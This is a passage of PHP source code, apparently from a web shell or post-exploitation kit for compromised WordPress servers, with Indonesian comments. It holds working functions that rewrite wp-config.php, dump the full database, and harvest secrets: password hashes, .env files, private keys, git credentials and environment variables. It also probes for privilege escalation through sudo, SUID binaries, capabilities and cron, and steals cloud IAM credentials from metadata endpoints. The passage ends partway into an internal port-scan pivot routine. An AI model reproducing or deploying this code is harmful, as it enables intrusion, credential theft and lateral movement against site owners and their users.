        if (!@is_file($bak)) @copy($p, $bak);
        if (@file_put_contents($p, $new) === false) return ['ok' => false, 'error' => 'gagal tulis wp-config.php'];
        if (function_exists('opcache_invalidate')) @opcache_invalidate($p, true);
        return ['ok' => true, 'path' => $p, 'key' => $key, 'action' => $n > 0 ? 'replaced' : 'added', 'backup' => $bak];
    }
    function bbhx_s_wpconfig_restore() {
        $p = bbhx_s_wpconfig_path();
        if ($p === '') return ['ok' => false, 'error' => 'wp-config.php tidak ketemu'];
        $bak = $p . '.bbhx-bak';
        if (!@is_file($bak)) return ['ok' => false, 'error' => 'backup tidak ada: ' . $bak];
        if (!@is_writable($p)) return ['ok' => false, 'error' => 'wp-config.php tidak writable: ' . $p];
        if (!@copy($bak, $p)) return ['ok' => false, 'error' => 'gagal restore dari ' . $bak];
        if (function_exists('opcache_invalidate')) @opcache_invalidate($p, true);
        @unlink($bak);
        return ['ok' => true, 'path' => $p, 'restored_from' => $bak];
    }
    function bbhx_s_dump($only, $file) {
        list($m, $err) = bbhx_s_db();
        if (!$m) return ['ok' => false, 'error' => $err];
        $db = '';
        $r0 = $m->query('SELECT DATABASE()');
        if ($r0 && ($row0 = $r0->fetch_row())) $db = (string) $row0[0];
        $tables = [];
        $res = $m->query('SHOW TABLES');
        if ($res) { while ($row = $res->fetch_row()) $tables[] = (string) $row[0]; $res->free(); }
        if ($only) $tables = array_values(array_intersect($tables, $only));
        while (ob_get_level() > 0) { @ob_end_clean(); }
        if (!headers_sent()) {
            @header('Content-Type: ' . ($file ? 'application/sql' : 'text/plain') . '; charset=utf-8');
            if ($file) @header('Content-Disposition: attachment; filename="' . preg_replace('/[^a-zA-Z0-9_.\-]/', '_', $db !== '' ? $db : 'dump') . '.sql"');
        }
        echo "-- bbhx dump " . date('c') . " db=" . $db . "\nSET NAMES utf8mb4;\nSET FOREIGN_KEY_CHECKS=0;\n";
        foreach ($tables as $t) {
            $cr = $m->query('SHOW CREATE TABLE `' . str_replace('`', '``', $t) . '`');
            if (!$cr) continue;
            $row = $cr->fetch_row();
            $cr->free();
            echo "\n-- Tabel " . $t . "\nDROP TABLE IF EXISTS `" . $t . "`;\n" . ($row[1] ?? '') . ";\n";
            $rr = $m->query('SELECT * FROM `' . str_replace('`', '``', $t) . '`', MYSQLI_USE_RESULT);
            if (!$rr) continue;
            $n = 0;
            while ($row = $rr->fetch_row()) {
                $vals = [];
                foreach ($row as $v) $vals[] = $v === null ? 'NULL' : "'" . $m->real_escape_string((string) $v) . "'";
                echo 'INSERT INTO `' . $t . '` VALUES (' . implode(',', $vals) . ");\n";
                if ((++$n % 500) === 0) { @flush(); }
            }
            $rr->free();
        }
        echo "\nSET FOREIGN_KEY_CHECKS=1;\n";
        exit;
    }
    function bbhx_s_wpconfig_path() {
        $c = [];
        if (defined('ABSPATH')) $c[] = rtrim(ABSPATH, '/\\') . '/wp-config.php';
        $dr = rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\');
        if ($dr !== '') $c[] = $dr . '/wp-config.php';
        $d = __DIR__;
        for ($i = 0; $i < 7 && $d; $i++) { $c[] = $d . '/wp-config.php'; $nd = dirname($d); if ($nd === $d) break; $d = $nd; }
        if (function_exists('getcwd')) {
            $d = getcwd();
            for ($i = 0; $i < 7 && $d; $i++) { $c[] = $d . '/wp-config.php'; $nd = dirname($d); if ($nd === $d) break; $d = $nd; }
        }
        foreach ($c as $p) { if (@is_file($p)) return $p; }
        return '';
    }
    function bbhx_s_info() {
        $u = @get_current_user();
        if (function_exists('posix_geteuid') && function_exists('posix_getpwuid')) {
            $pw = @posix_getpwuid(@posix_geteuid());
            if (is_array($pw) && !empty($pw['name'])) $u = $pw['name'];
        }
        $i = [
            'php' => PHP_VERSION, 'sapi' => PHP_SAPI, 'os' => PHP_OS, 'uname' => @php_uname(),
            'user' => $u, 'pid' => @getmypid(), 'cwd' => @getcwd(),
            'uid_gid' => function_exists('posix_geteuid') ? (@posix_geteuid() . ':' . @posix_getegid()) : '',
            'doc_root' => (string) ($_SERVER['DOCUMENT_ROOT'] ?? ''),
            'server' => (string) ($_SERVER['SERVER_SOFTWARE'] ?? ''),
            'server_addr' => (string) ($_SERVER['SERVER_ADDR'] ?? ''),
            'server_name' => (string) ($_SERVER['SERVER_NAME'] ?? ''),
            'https' => (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 1 : 0,
            'self' => BBHX_SELF, 'self_url' => bbhx_s_url(BBHX_SELF),
            'shell_version' => 4, 'key_required' => (BBHX_KEY !== '') ? 1 : 0,
            'exec_engine' => bbhx_s_engine(),
            'bypass' => [
                'pcntl_exec' => bbhx_s_pcntl_ok(),
                'ffi' => class_exists('FFI'),
                'com' => (class_exists('COM') && stripos(PHP_OS, 'WIN') === 0),
                'ld_preload' => bbhx_s_ldp_ready(),
            ],
            'disable_functions' => implode(',', bbhx_s_disabled()),
            'open_basedir' => (string) ini_get('open_basedir'),
            'memory_limit' => (string) ini_get('memory_limit'),
            'max_execution_time' => (string) ini_get('max_execution_time'),
            'upload_max_filesize' => (string) ini_get('upload_max_filesize'),
            'post_max_size' => (string) ini_get('post_max_size'),
            'free_space' => @disk_free_space(__DIR__),
            'total_space' => @disk_total_space(__DIR__),
            'ext' => [
                'mysqli' => class_exists('mysqli'),
                'pdo_mysql' => extension_loaded('pdo_mysql'),
                'curl' => function_exists('curl_init'),
                'openssl' => extension_loaded('openssl'),
                'gd' => function_exists('imagecreatetruecolor'),
                'zip' => class_exists('ZipArchive'),
                'posix' => function_exists('posix_geteuid'),
                'proc_open' => function_exists('proc_open'),
                'pcntl' => function_exists('pcntl_fork') && function_exists('pcntl_exec'),
                'ffi' => class_exists('FFI'),
                'com' => class_exists('COM'),
                'ld_preload' => bbhx_s_ldp_ready(),
                'wp_cli_phar' => (function_exists('bbhx_s_which') && bbhx_s_which('wp') !== '') || @is_file(rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\') . '/wp-cli.phar'),
            ],
        ];
        $w = ['wp_config' => '', 'db_name' => '', 'db_user' => '', 'db_pass' => '', 'db_host' => '', 'table_prefix' => '', 'wp_version' => ''];
        $cfg = bbhx_s_wpconfig_path();
        if ($cfg !== '') {
            $w['wp_config'] = $cfg;
            $src = (string) @file_get_contents($cfg);
            foreach (['DB_NAME' => 'db_name', 'DB_USER' => 'db_user', 'DB_PASSWORD' => 'db_pass', 'DB_HOST' => 'db_host'] as $k => $f) {
                if (preg_match('/define\s*\(\s*[\'"]' . $k . '[\'"]\s*,\s*[\'"]([^\'"]*)[\'"]\s*\)/i', $src, $m)) {
                    $w[$f] = $m[1];
                    $w[strtolower($k)] = $m[1];
                }
            }
            if (preg_match('/\$table_prefix\s*=\s*[\'"]([^\'"]+)[\'"]/', $src, $m)) $w['table_prefix'] = $m[1];
        }
        $vp = '';
        if (defined('ABSPATH')) $vp = rtrim(ABSPATH, '/\\') . '/wp-includes/version.php';
        if ($vp === '' || !@is_file($vp)) { if ($cfg !== '') $vp = dirname($cfg) . '/wp-includes/version.php'; }
        if ($vp !== '' && @is_file($vp)) {
            $v = (string) @file_get_contents($vp);
            if (preg_match('/\$wp_version\s*=\s*[\'"]([^\'"]+)[\'"]/', $v, $m)) $w['wp_version'] = $m[1];
        }
        return array_merge($i, $w);
    }
    function bbhx_s_url($path) {
        $dr = rtrim(str_replace('\\', '/', (string) ($_SERVER['DOCUMENT_ROOT'] ?? '')), '/');
        $p = str_replace('\\', '/', (string) $path);
        if ($dr !== '' && stripos($p, $dr) === 0) $p = substr($p, strlen($dr));
        return $p;
    }
    function bbhx_s_abs($p) {
        $p = (string) $p;
        if ($p === '') return (string) getcwd();
        if (preg_match('#^([A-Za-z]:[\\\\/]|/)#', $p)) return $p;
        return rtrim((string) getcwd(), '/\\') . DIRECTORY_SEPARATOR . $p;
    }
    function bbhx_s_db() {
        $w = bbhx_s_info();
        if ($w['db_name'] === '') return [null, 'wp-config/DB_NAME tidak ketemu'];
        if (!class_exists('mysqli')) return [null, 'mysqli tidak tersedia'];
        $host = $w['db_host']; $port = null;
        if (strpos($host, ':') !== false && strpos($host, '/') === false) { list($host, $port) = explode(':', $host, 2); }
        try {
            $m = @new mysqli($host, $w['db_user'], $w['db_pass'], $w['db_name'], $port !== null ? (int) $port : null);
        } catch (Throwable $e) {
            return [null, 'mysqli: ' . $e->getMessage()];
        }
        if (!$m || $m->connect_errno) return [null, 'mysqli connect gagal: ' . ($m ? $m->connect_error : 'n/a')];
        @$m->set_charset('utf8mb4');
        return [$m, null];
    }
    function bbhx_s_sql($q) {
        $q = trim((string) $q);
        if ($q === '') return ['ok' => false, 'error' => 'query kosong'];
        list($m, $err) = bbhx_s_db();
        if (!$m) return ['ok' => false, 'error' => $err];
        try {
            $res = $m->query($q);
            if ($res === false) return ['ok' => false, 'error' => $m->error];
            if ($res === true) return ['ok' => true, 'type' => 'exec', 'affected' => $m->affected_rows, 'insert_id' => $m->insert_id];
            $cols = [];
            foreach ($res->fetch_fields() as $f) $cols[] = $f->name;
            $rows = []; $n = 0;
            while ($row = $res->fetch_row()) { $rows[] = $row; if (++$n >= 2000) break; }
            $res->free();
            return ['ok' => true, 'type' => 'rows', 'columns' => $cols, 'rows' => $rows, 'count' => count($rows), 'truncated' => $n >= 2000];
        } catch (Throwable $e) {
            return ['ok' => false, 'error' => $e->getMessage()];
        }
    }
    function bbhx_s_ls($dir) {
        $dir = bbhx_s_abs($dir);
        if (!@is_dir($dir)) return ['ok' => false, 'error' => 'bukan folder: ' . $dir];
        $dh = @opendir($dir);
        if (!$dh) return ['ok' => false, 'error' => 'tidak bisa buka folder: ' . $dir];
        $items = [];
        while (($e = @readdir($dh)) !== false) {
            if ($e === '.' || $e === '..') continue;
            $p = rtrim($dir, '/\\') . DIRECTORY_SEPARATOR . $e;
            $st = @stat($p);
            $isDir = @is_dir($p);
            $items[] = [
                'name' => $e, 'path' => $p, 'type' => $isDir ? 'dir' : (@is_link($p) ? 'link' : 'file'),
                'size' => $st ? $st['size'] : 0, 'mtime' => $st ? $st['mtime'] : 0,
                'perm' => $st ? substr(sprintf('%o', $st['mode']), -4) : '', 'writable' => @is_writable($p),
            ];
        }
        @closedir($dh);
        usort($items, function ($a, $b) {
            if ($a['type'] === 'dir' && $b['type'] !== 'dir') return -1;
            if ($a['type'] !== 'dir' && $b['type'] === 'dir') return 1;
            return strcasecmp($a['name'], $b['name']);
        });
        $parent = dirname($dir);
        if ($parent === $dir) $parent = '';
        return ['ok' => true, 'dir' => $dir, 'parent' => $parent, 'items' => $items];
    }
    function bbhx_s_find($dir, $q, $max = 200) {
        $dir = bbhx_s_abs($dir);
        if (!@is_dir($dir)) return ['ok' => false, 'error' => 'bukan folder: ' . $dir];
        $q = (string) $q;
        if ($q === '') return ['ok' => false, 'error' => 'q kosong'];
        $hasWild = (strpos($q, '*') !== false || strpos($q, '?') !== false);
        $rx = '/^' . str_replace(['\*', '\?'], ['.*', '.'], preg_quote($q, '/')) . '$/i';
        $res = [];
        $walk = function ($d, $depth) use (&$walk, &$res, $q, $max, $hasWild, $rx) {
            if ($depth > 8 || count($res) >= $max) return;
            $items = @scandir($d);
            if (!is_array($items)) return;
            foreach ($items as $e) {
                if ($e === '.' || $e === '..') continue;
                $p = rtrim($d, '/\\') . DIRECTORY_SEPARATOR . $e;
                $match = $hasWild ? (bool) preg_match($rx, $e) : (stripos($e, $q) !== false);
                if ($match) {
                    $st = @stat($p);
                    $res[] = ['name' => $e, 'path' => $p, 'type' => @is_dir($p) ? 'dir' : 'file', 'size' => $st ? $st['size'] : 0, 'mtime' => $st ? $st['mtime'] : 0];
                    if (count($res) >= $max) return;
                }
                if (@is_dir($p) && !@is_link($p)) $walk($p, $depth + 1);
            }
        };
        $walk($dir, 0);
        return ['ok' => true, 'dir' => $dir, 'q' => $q, 'items' => $res, 'truncated' => count($res) >= $max];
    }
    function bbhx_s_rrm($p) {
        if (@is_link($p) || @is_file($p)) return @unlink($p);
        if (@is_dir($p)) {
            $items = @scandir($p);
            if (is_array($items)) foreach ($items as $e) { if ($e === '.' || $e === '..') continue; bbhx_s_rrm(rtrim($p, '/\\') . DIRECTORY_SEPARATOR . $e); }
            return @rmdir($p);
        }
        return false;
    }

    /** env yang kelihatan sensitif (PASS/SECRET/TOKEN/KEY/AWS/API/DB_/MYSQL...) buat harvest/pivot/privesc. */
    function bbhx_s_env_secrets($max = 60) {
        $all = @getenv();
        if (!is_array($all)) $all = [];
        foreach ([$_SERVER, $_ENV] as $src) {
            if (!is_array($src)) continue;
            foreach ($src as $k => $v) { if (!isset($all[$k]) && (is_string($v) || is_int($v) || is_float($v))) $all[$k] = (string) $v; }
        }
        $out = [];
        foreach ($all as $k => $v) {
            $k = (string) $k; $v = (string) $v;
            if ($v === '' || strlen($v) > 4096) continue;
            if (preg_match('/(PASS|PWD|SECRET|TOKEN|API_?KEY|ACCESS_KEY|PRIVATE_KEY|CREDENTIAL|AUTH|DB_|MYSQL|AWS_|WEBHOOK)/i', $k)) {
                $out[$k] = strlen($v) > 300 ? substr($v, 0, 300) . '...' : $v;
                if (count($out) >= $max) break;
            }
        }
        return $out;
    }
    /** folder akar buat scan file harvest: document_root, cwd, folder shell; duplikat/nested di-skip. */
    function bbhx_s_scan_bases() {
        $cand = [];
        $dr = rtrim(str_replace('\\', '/', (string) ($_SERVER['DOCUMENT_ROOT'] ?? '')), '/');
        $hasDoc = ($dr !== '' && @is_dir($dr));
        if ($hasDoc) $cand[] = $dr;
        $cw = str_replace('\\', '/', (string) @getcwd());
        if ($cw !== '' && @is_dir($cw)) $cand[] = $cw;
        $sd = str_replace('\\', '/', dirname(BBHX_SELF));
        if ($sd !== '' && @is_dir($sd)) $cand[] = $sd;
        $out = []; $seen = [];
        usort($cand, function ($a, $b) { return strlen($a) <=> strlen($b); });
        foreach ($cand as $d) {
            $r = @realpath($d);
            $k = strtolower(str_replace('\\', '/', $r !== false ? $r : $d));
            $dup = false;
            foreach ($seen as $sr) { if ($k === $sr || strpos($k, $sr . '/') === 0) { $dup = true; break; } }
            if (!$dup) { $seen[] = $k; $out[] = $d; }
        }
        return $out;
    }
    /** HARVEST: wp-config + DB (user hash, option sensitif) + .env/.git/config/key/backup/log + env var. */
    function bbhx_s_harvest() {
        $res = ['ok' => true, 'ts' => date('c')];
        $cfgPath = bbhx_s_wpconfig_path();
        $cfg = ['found' => false, 'path' => $cfgPath, 'writable' => false, 'table_prefix' => '', 'defines' => [], 'secrets' => []];
        if ($cfgPath !== '') {
            $src = (string) @file_get_contents($cfgPath);
            $defs = [];
            if (preg_match_all('/define\s*\(\s*([\'"])([A-Za-z0-9_]+)\1\s*,\s*([\'"])((?:\\\\.|(?!\3).)*)\3\s*\)/i', $src, $m, PREG_SET_ORDER)) {
                foreach ($m as $x) $defs[$x[2]] = stripslashes($x[4]);
            }
            $prefix = '';
            if (preg_match('/\$table_prefix\s*=\s*[\'"]([^\'"]+)[\'"]/', $src, $m2)) $prefix = $m2[1];
            $sec = [];
            foreach ($defs as $k => $v) {
                if ($v === '') continue;
                if (preg_match('/PASS|SECRET|KEY|SALT|TOKEN|AUTH|_USER$/i', (string) $k)) $sec[$k] = $v;
            }
            $cfg = ['found' => true, 'path' => $cfgPath, 'writable' => @is_writable($cfgPath), 'table_prefix' => $prefix, 'defines' => $defs, 'secrets' => $sec];
        }
        $res['wp_config'] = $cfg;
        $prefix = (string) ($cfg['table_prefix'] ?? '');
        if ($prefix === '') $prefix = 'wp_';
        $pt = '`' . str_replace('`', '``', $prefix);
        $db = ['ok' => false, 'users' => [], 'options' => [], 'spam_comments' => 0];
        list($m, $err) = bbhx_s_db();
        if (!$m) {
            $db['error'] = (string) $err;
        } else {
            $db['ok'] = true;
            $q = @$m->query("SELECT ID, user_login, user_pass, user_email, user_registered FROM {$pt}users` ORDER BY ID ASC LIMIT 500");
            if ($q) {
                while ($r = $q->fetch_assoc()) {
                    $h = (string) $r['user_pass'];
                    $ht = (strpos($h, '$wp$') === 0) ? 'wp' : ((strpos($h, '$P$') === 0 || strpos($h, '$H$') === 0) ? 'phpass' : 'other');
                    $db['users'][] = ['id' => (int) $r['ID'], 'login' => (string) $r['user_login'], 'hash' => $h, 'hash_type' => $ht, 'email' => (string) $r['user_email'], 'registered' => (string) $r['user_registered']];
                }
                $q->free();
            }
            $oq = @$m->query("SELECT option_name, option_value FROM {$pt}options` WHERE option_name REGEXP 'pass|secret|token|api_?key|license|_key|aws|smtp|webhook|private' LIMIT 120");
            if ($oq) {
                while ($r = $oq->fetch_assoc()) {
                    $v = (string) $r['option_value'];
                    $db['options'][] = ['name' => (string) $r['option_name'], 'value' => strlen($v) > 400 ? substr($v, 0, 400) . '...' : $v, 'bytes' => strlen($v)];
                }
                $oq->free();
            }
            $cq = @$m->query("SELECT COUNT(*) FROM {$pt}comments` WHERE comment_author LIKE 'bbhx%'");
            if ($cq) { $rr = $cq->fetch_row(); $db['spam_comments'] = (int) ($rr[0] ?? 0); $cq->free(); }
            $m->close();
        }
        $res['db'] = $db;
        $envs = []; $git = []; $keys = []; $backups = []; $logs = [];
        $maxFiles = 3000; $seen = 0;
        $reEnv = '/^(\.env(?:\..+)?|env\.php|secrets?\.(?:json|ya?ml|txt))$/i';
        $reKey = '/(\.pem|\.key|\.ppk|id_rsa|id_dsa|id_ecdsa|id_ed25519)$/i';
        $reBak = '/(\.sql(\.gz)?|\.bak|\.old|\.orig|~|\.dump|\.zip|\.tar(\.gz)?|\.tgz|\.7z|\.rar|wp-config\.php\.[a-z0-9]+)$/i';
        $reLog = '/^(debug\.log|error_log|access\.log|error\.log|php_errorlog)$/i';
        $walk = function ($dir, $depth) use (&$walk, &$envs, &$keys, &$backups, &$logs, &$seen, $maxFiles, $reEnv, $reKey, $reBak, $reLog) {
            if ($depth > 4 || $seen >= $maxFiles) return;
            $items = @scandir($dir);
            if (!is_array($items)) return;
            foreach ($items as $e) {
                if ($e === '.' || $e === '..' || $e === '.git' || $e === 'node_modules' || $e === 'wp-includes' || $e === 'wp-admin') continue;
                $p = rtrim($dir, '/\\') . DIRECTORY_SEPARATOR . $e;
                if (++$seen > $maxFiles) return;
                if (@is_dir($p) && !@is_link($p)) { $walk($p, $depth + 1); continue; }
                if (!@is_file($p)) continue;
                $bn = (string) $e; $sz = (int) @filesize($p);
                if (preg_match($reEnv, $bn)) {
                    $raw = (string) @file_get_contents($p, false, null, 0, 65536);
                    $vars = [];
                    foreach (preg_split('/\r\n|\r|\n/', $raw) as $line) {
                        $line = trim($line);
                        if ($line === '' || $line[0] === '#') continue;
                        if (preg_match('/^(?:export\s+)?([A-Za-z_][A-Za-z0-9_.-]*)\s*=\s*(.*)$/', $line, $mm)) {
                            $v = trim($mm[2]);
                            if (strlen($v) >= 2 && (($v[0] === '"' && substr($v, -1) === '"') || ($v[0] === "'" && substr($v, -1) === "'"))) $v = substr($v, 1, -1);
                            $vars[$mm[1]] = strlen($v) > 300 ? substr($v, 0, 300) . '...' : $v;
                        }
                    }
                    if ($vars) $envs[] = ['path' => $p, 'bytes' => $sz, 'vars' => $vars];
                } elseif (preg_match($reKey, $bn) || preg_match('/-----BEGIN [A-Z ]*PRIVATE KEY-----/', (string) @file_get_contents($p, false, null, 0, 200))) {
                    $head = (string) @file_get_contents($p, false, null, 0, 160);
                    $first = trim((string) strtok($head, "\n"));
                    $keys[] = ['path' => $p, 'bytes' => $sz, 'preview' => substr($first, 0, 80), 'private' => (strpos($head, 'PRIVATE KEY') !== false)];
                } elseif (preg_match($reBak, $bn)) {
                    $backups[] = ['path' => $p, 'bytes' => $sz];
                } elseif (preg_match($reLog, $bn)) {
                    $logs[] = ['path' => $p, 'bytes' => $sz];
                }
            }
        };
        $bases = bbhx_s_scan_bases();
        foreach ($bases as $b) $walk($b, 0);
        foreach ($bases as $b) {
            $gc = rtrim($b, '/\\') . '/.git/config';
            if (!@is_file($gc)) continue;
            $raw = (string) @file_get_contents($gc, false, null, 0, 65536);
            $urls = [];
            if (preg_match_all('/^\s*url\s*=\s*(.+)$/mi', $raw, $mm)) {
                foreach ($mm[1] as $u) {
                    $u = trim($u);
                    if (preg_match('#^[a-z0-9+.-]+://[^/@:\s]+:[^/@\s]+@#i', $u)) $u = preg_replace('#(://[^/@:\s]+):[^/@\s]*@#', '$1:***@', $u);
                    $urls[] = $u;
                }
            }
            $git[] = ['path' => $gc, 'remotes' => array_values(array_unique($urls)), 'has_credentials' => (bool) preg_match('/^\s*url\s*=\s*[a-z0-9+.-]+:\/\/[^\/@\s]+:[^\/@\s]+@/mi', $raw)];
        }
        $res['env'] = $envs;
        $res['git'] = $git;
        $res['keys'] = $keys;
        $res['backups'] = array_slice($backups, 0, 80);
        $res['backups_truncated'] = count($backups) > 80;
        $res['logs'] = array_slice($logs, 0, 40);
        $res['env_vars'] = bbhx_s_env_secrets();
        return $res;
    }
    /** PRIVESC: checklist cepat naik hak (sudo, SUID/SGID, caps, cron, docker, shadow, file writable, env). */
    function bbhx_s_privesc() {
        $win = stripos(PHP_OS, 'WIN') === 0;
        $r = ['ok' => true, 'os' => PHP_OS, 'uname' => @php_uname(), 'user' => '', 'uid' => null, 'gid' => null,
            'root' => false, 'potentials' => [], 'sudo' => '', 'suid' => [], 'caps' => [], 'cron_writable' => [],
            'docker_sock' => null, 'shadow_readable' => false, 'wp_config' => null, 'env_secrets' => []];
        if (function_exists('posix_geteuid') && function_exists('posix_getpwuid')) {
            $u = @posix_getpwuid(@posix_geteuid());
            if (is_array($u)) { $r['user'] = (string) $u['name']; $r['uid'] = (int) $u['uid']; }
            if (function_exists('posix_getegid')) $r['gid'] = @posix_getegid();
        }
        if ($r['user'] === '') $r['user'] = (string) @get_current_user();
        if ($win) { $w = trim(bbhx_s_exec('whoami')); if ($w !== '' && strpos($w, '[bbhx]') !== 0) $r['user'] = $w; }
        $r['id'] = trim(bbhx_s_exec($win ? 'whoami /groups' : 'id'));
        $r['root'] = ($r['uid'] === 0) || strtolower((string) $r['user']) === 'root' || (bool) preg_match('/\b(cn=root|uid=0)\b/', (string) $r['id']);
        if ($r['root']) $r['potentials'][] = 'sudah root/administrator';
        $r['env_secrets'] = bbhx_s_env_secrets();
        $cfg = bbhx_s_wpconfig_path();
        if ($cfg !== '') {
            $w = @is_writable($cfg);
            $r['wp_config'] = ['path' => $cfg, 'writable' => $w];
            if ($w) $r['potentials'][] = 'wp-config.php writable (bisa edit define / inject)';
        }
        foreach (['/var/run/docker.sock', '/run/docker.sock', '/run/podman/podman.sock'] as $sock) {
            if (@file_exists($sock)) {
                $r['docker_sock'] = ['path' => $sock, 'writable' => @is_writable($sock)];
                if ($r['docker_sock']['writable']) $r['potentials'][] = 'docker socket writable: ' . $sock;
                break;
            }
        }
        if (@is_readable('/etc/shadow')) { $r['shadow_readable'] = true; $r['potentials'][] = '/etc/shadow readable'; }
        if (!$win) {
            $sudoBin = trim(bbhx_s_exec('command -v sudo'));
            if ($sudoBin !== '' && $sudoBin[0] === '/' && $r['uid'] !== null && $r['uid'] !== 0) {
                $o = trim(bbhx_s_exec('sudo -n -l 2>&1'));
                $r['sudo'] = $o;
                if (preg_match('/NOPASSWD|\(ALL(?::ALL)?\)\s+ALL/i', $o) && stripos($o, 'password is required') === false && stripos($o, 'not allowed') === false) $r['potentials'][] = 'sudo NOPASSWD terdeteksi (cek output sudo)';
            }
            $o = trim(bbhx_s_exec('timeout 10 find / -xdev \( -perm -4000 -o -perm -2000 \) -type f 2>/dev/null'));
            $lines = [];
            foreach (preg_split('/\r\n|\r|\n/', $o) as $ln) { $ln = trim($ln); if ($ln !== '' && $ln[0] === '/') $lines[] = $ln; }
            $r['suid'] = array_slice($lines, 0, 200);
            foreach (array_slice($lines, 0, 60) as $s) {
                if (preg_match('#/(nmap|find|vim|vi|less|more|bash|sh|dash|zsh|python[0-9.]*|perl|ruby|php[0-9.]*|awk|env|tar|zip|cp|mv|pkexec|su|mount|chsh|chfn|newgrp|gdb|nano|journalctl|systemctl|docker|kubectl)$#', $s)) $r['potentials'][] = 'SUID/SGID menarik: ' . $s;
            }
            $gcBin = trim(bbhx_s_exec('command -v getcap'));
            if ($gcBin !== '' && $gcBin[0] === '/') {
                $o2 = trim(bbhx_s_exec('timeout 8 getcap -r / 2>/dev/null'));
                $cl = [];
                foreach (preg_split('/\r\n|\r|\n/', $o2) as $ln) { $ln = trim($ln); if ($ln !== '' && strpos($ln, '=') !== false) $cl[] = $ln; }
                $r['caps'] = array_slice($cl, 0, 100);
                foreach (array_slice($cl, 0, 40) as $c) {
                    if (preg_match('/cap_(setuid|setgid|dac_read_search|sys_admin|sys_ptrace|net_raw|sys_module)/', $c)) $r['potentials'][] = 'capability menarik: ' . $c;
                }
            }
            foreach (['/etc/crontab', '/etc/cron.d', '/etc/cron.daily', '/etc/cron.hourly', '/etc/cron.weekly', '/etc/cron.monthly', '/var/spool/cron', '/var/spool/cron/crontabs'] as $cp) {
                if (@file_exists($cp) && @is_writable($cp)) $r['cron_writable'][] = $cp;
            }
            if ($r['cron_writable']) $r['potentials'][] = 'cron writable: ' . implode(', ', $r['cron_writable']);
            foreach (['/etc/passwd', '/etc/shadow', '/etc/sudoers', '/root/.ssh/authorized_keys'] as $wf) {
                if (@file_exists($wf) && @is_writable($wf)) $r['potentials'][] = $wf . ' writable';
            }
        }
        $cw = (string) @getcwd();
        if ($cw !== '' && @is_writable($cw)) $r['potentials'][] = 'cwd writable: ' . $cw;
        $r['potentials'] = array_values(array_unique($r['potentials']));
        return $r;
    }
    /** HTTP GET sederhana via stream (timeout pendek) buat metadata cloud. */
    function bbhx_s_http_get($url, $headers = [], $timeout = 0.8) {
        if (!function_exists('file_get_contents')) return [0, ''];
        $opts = ['method' => 'GET', 'timeout' => (float) $timeout, 'ignore_errors' => true, 'follow_location' => 0];
        if ($headers) $opts['header'] = implode("\r\n", $headers) . "\r\n";
        $ctx = @stream_context_create(['http' => $opts]);
        $http_response_header = [];
        $body = @file_get_contents($url, false, $ctx);
        $code = 0;
        if (is_array($http_response_header) && !empty($http_response_header[0]) && preg_match('/\s(\d{3})\b/', (string) $http_response_header[0], $m)) $code = (int) $m[1];
        return [$code, $body === false ? '' : (string) $body];
    }
    /** Cek metadata cloud (AWS IMDSv1/v2, GCP, Azure, DO, Alibaba, OpenStack) — timeout pendek per endpoint. */
    function bbhx_s_metadata($timeout = 0.8) {
        $out = [];
        $checks = [
            ['aws', 'http://169.254.169.254/latest/meta-data/', []],
            ['digitalocean', 'http://169.254.169.254/metadata/v1/', []],
            ['azure', 'http://169.254.169.254/metadata/instance?api-version=2021-02-01', ['Metadata: true']],
            ['openstack', 'http://169.254.169.254/openstack/latest/meta_data.json', []],
            ['gcp', 'http://metadata.google.internal/computeMetadata/v1/?recursive=true', ['Metadata-Flavor: Google']],
            ['alibaba', 'http://100.100.100.200/latest/meta-data/', []],
        ];
        foreach ($checks as $c) {
            list($code, $body) = bbhx_s_http_get($c[1], $c[2], $timeout);
            if ($code > 0 && $body !== '' && stripos($body, 'Not Found') === false && stripos($body, '<html') === false) {
                $out[] = ['name' => $c[0], 'url' => $c[1], 'code' => $code, 'body' => strlen($body) > 1200 ? substr($body, 0, 1200) . '...' : $body];
            }
        }
        $tokCtx = @stream_context_create(['http' => ['method' => 'PUT', 'timeout' => (float) $timeout, 'ignore_errors' => true, 'header' => "X-aws-ec2-metadata-token-ttl-seconds: 60\r\n"]]);
        $tok = @file_get_contents('http://169.254.169.254/latest/api/token', false, $tokCtx);
        if (is_string($tok) && trim($tok) !== '') {
            $h = ['X-aws-ec2-metadata-token: ' . trim($tok)];
            list($c1, $role) = bbhx_s_http_get('http://169.254.169.254/latest/meta-data/iam/security-credentials/', $h, $timeout);
            if ($c1 === 200 && trim($role) !== '') {
                $role = trim(strtok($role, "\n"));
                list($c2, $cred) = bbhx_s_http_get('http://169.254.169.254/latest/meta-data/iam/security-credentials/' . rawurlencode($role), $h, $timeout);
                if ($c2 === 200 && $cred !== '') $out[] = ['name' => 'aws-imdsv2', 'url' => 'iam/security-credentials/' . $role, 'code' => 200, 'body' => substr($cred, 0, 1200)];
            }
        }
        return $out;
    }
    /** PIVOT: scan port loopback + SERVER_ADDR + gateway (+h host manual) + banner grab + metadata cloud + env + container. */
    function bbhx_s_pivot($hosts = '', $ports = '', $timeout = 0.3, $doMeta = true) {
        $t0 = microtime(true);
        $targets = [];
        $add = function ($h) use (&$targets) {
            $h = trim((string) $h);
            if ($h !== '' && filter_var($h, FILTER_VALIDATE_IP) && !in_array($h, $targets, true)) $targets[] = $h;
        };
        $add('127.0.0.1');
        $add((string) ($_SERVER['SERVER_ADDR'] ?? ''));
        $hn = (string) @gethostname();
        if ($hn !== '') { $ip = @gethostbyname($hn); if ($ip !== $hn) $add($ip); }
        $rt = @file_get_contents('/proc/net/route');
        if (is_string($rt) && $rt !== '') {
            foreach (preg_split('/\r\n|\r|\n/', $rt) as $i => $line) {
                if ($i === 0 || trim($line) === '') continue;
                $f = preg_split('/\s+/', trim($line));
                if (is_array($f) && count($f) >= 4 && $f[1] === '00000000') $add(long2ip((int) hexdec($f[2])));
            }
        }
        foreach (array_filter(array_map('trim', explode(',', (string) $hosts))) as $h) {
            if (filter_var($h, FILTER_VALIDATE_IP)) $add($h);
            elseif (preg_match('/^[a-z0-9.-]+$/i', $h)) { $ip = @gethostbyname($h); if ($ip !== $h) $add($ip); }
        }
        $defPorts = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995, 1433, 1521, 2049, 2375, 2376, 3000, 3306, 3389, 5432, 5672, 6379, 8080, 8081, 8443, 9000, 9090, 9200, 11211, 27017];
        $pl = [];
